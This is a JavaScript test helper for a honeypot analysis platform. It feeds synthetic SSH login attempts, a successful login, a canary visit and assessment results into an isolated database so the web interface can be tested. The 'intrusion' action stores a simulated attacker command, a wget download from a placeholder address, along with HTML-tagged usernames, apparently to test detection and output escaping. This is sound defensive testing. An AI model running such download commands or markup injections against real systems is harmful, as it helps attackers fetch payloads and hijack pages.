// What happens outside the web interface during a browser test: attacks, analysis and the assessment runner. verify_web.py mounts it beside the isolated database only.
import { randomUUID } from 'node:crypto';
import { readFileSync } from 'node:fs';
import pg from '/app/node_modules/pg/lib/index.js';
import { labInstances } from '/app/dist/modules/assurance/lab.js';
import { AssessmentRequestRepository } from '/app/dist/modules/assurance/management.js';
import { AssuranceRepository } from '/app/dist/modules/assurance/repository.js';
import { AnalysisStore } from '/app/dist/modules/intelligence/automatic.js';
import { DetectionSettingsRepository } from '/app/dist/modules/intelligence/detection.js';
import { NormalizingEventStore } from '/app/dist/modules/normalization/processor.js';

const pool = (user, file) => new pg.Pool({ host: 'postgres', database: 'hia', user, password: readFileSync(`/run/postgres/${file}`, 'utf8'), max: 1 });
const admin = pool('hia_admin', 'password'), app = pool('hia_app', 'app-password'), [cowrie, canary] = labInstances, [action, first, second] = process.argv.slice(2);
const save = (instance, event) => new NormalizingEventStore(app).insert({ version: 1, eventId: randomUUID(), sourceId: instance.sourceId, sourceType: instance.honeypotType, receivedAt: new Date().toISOString(), rawEvent: JSON.stringify(event) });
const assurance = new AssuranceRepository(app), running = async () => (await app.query("SELECT assessment_id::text AS id FROM hia.assessments WHERE state = 'running'")).rows[0].id;
const actions = {
  /** Failed logins from one address, one visit to the other honeypot, and their analysis. */
  async attack() {
    const now = Date.now();
    for (let n = 0; n < Number(second); n++) await save(cowrie, { eventid: 'cowrie.login.failed', timestamp: new Date(now + n * 100).toISOString(), src_ip: first, protocol: 'ssh', session: 'flow', username: '<b>root</b>', password: 'synthetic-captured', message: 'login attempt [<b>root</b>/synthetic-captured] failed' });
    await save(canary, { logtype: 3000, utc_time: new Date(now + 5000).toISOString().replace('T', ' ').replace('Z', '000'), src_host: first, dst_port: 8080, logdata: { PATH: '/index.html', USERAGENT: 'synthetic' } });
    const analysis = new AnalysisStore(app);
    while (await analysis.processOne());
  },
  /** An accepted login after three failed ones, and a download. */
  async intrusion() {
    const now = Date.now(), send = (n, event) => save(cowrie, { timestamp: new Date(now + n * 100).toISOString(), src_ip: first, protocol: 'ssh', session: 'intrusion', ...event });
    for (let n = 0; n < 3; n++) await send(n, { eventid: 'cowrie.login.failed', username: 'visitor', password: 'synthetic-captured' });
    await send(3, { eventid: 'cowrie.login.success', username: 'visitor', password: 'synthetic-captured' });
    await send(4, { eventid: 'cowrie.command.input', input: 'wget http://192.0.2.1/<b>x</b>', message: 'CMD: wget http://192.0.2.1/<b>x</b>' });
    const analysis = new AnalysisStore(app);
    while (await analysis.processOne());
  },
  /** Another administrator's change of the first rule. */
  async settings() { const settings = new DetectionSettingsRepository(app), [{ key, revisionId }] = await settings.current(); await settings.update(key, revisionId, { enabled: true, threshold: Number(first), windowSeconds: Number(second) }); },
  async claim() { if (!await new AssessmentRequestRepository(app).claim(labInstances.map(({ instanceId }) => instanceId), 600_000)) throw new Error('Nothing to claim'); },
  async finish() {
    const id = await running(), at = new Date().toISOString(), results = { 'health.honeypot-container': 'Passed', 'health.expected-services': 'Passed', 'network.isolation': 'Passed', 'configuration.resource-limits': 'Failed', 'pipeline.rabbitmq': 'Not Assessed' };
    for (const [checkId, status] of Object.entries(results)) await assurance.record(id, { checkId, category: checkId.split('.')[0], status, startedAt: at, endedAt: at, evidence: status === 'Not Assessed' ? { reason: 'timed_out' } : { findings: [status === 'Failed' ? 'No memory limit is set' : 'Synthetic finding'] }, recommendation: status === 'Failed' ? 'Set a memory limit.' : null });
    if (!await assurance.complete(id, 'Failed', 5)) throw new Error('Not completed');
  },
  async interrupt() { await assurance.interrupt(await running()); },
  async expire() { await admin.query("UPDATE hia.assessment_requests SET expires_at = requested_at + interval '1 millisecond' WHERE state = 'pending'"); },
};
await actions[action]();
await Promise.all([admin.end(), app.end()]);
